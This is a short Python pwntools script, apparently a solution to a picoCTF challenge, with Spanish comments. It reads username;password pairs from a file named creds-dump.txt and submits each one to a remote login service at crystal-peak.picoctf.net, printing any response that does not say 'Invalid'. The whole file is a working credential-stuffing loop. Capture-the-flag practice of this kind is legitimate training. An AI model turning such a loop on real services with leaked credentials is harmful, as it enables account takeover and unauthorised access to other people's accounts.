from pwn import * 
import time
from concurrent.futures import ThreadPoolExecutor
port=60144 ##tu puerto
context.log_level='error'
curr=time.time()
cnt=100
with open("creds-dump.txt", "r") as f:
    for line in f:
        cnt+=1
        if(cnt%10==0):
            print("tiempo estimado: ", (time.time()-curr)*150)
            curr=time.time()
        r = remote("crystal-peak.picoctf.net",port)
        r.log_level='debug'

        coso=line.strip().split(";")
        r.sendline(coso[0].encode())
        r.sendline(coso[1].encode())
        txt=r.recvall().decode()
        if("Invalid" in txt):
            continue
        print(txt)
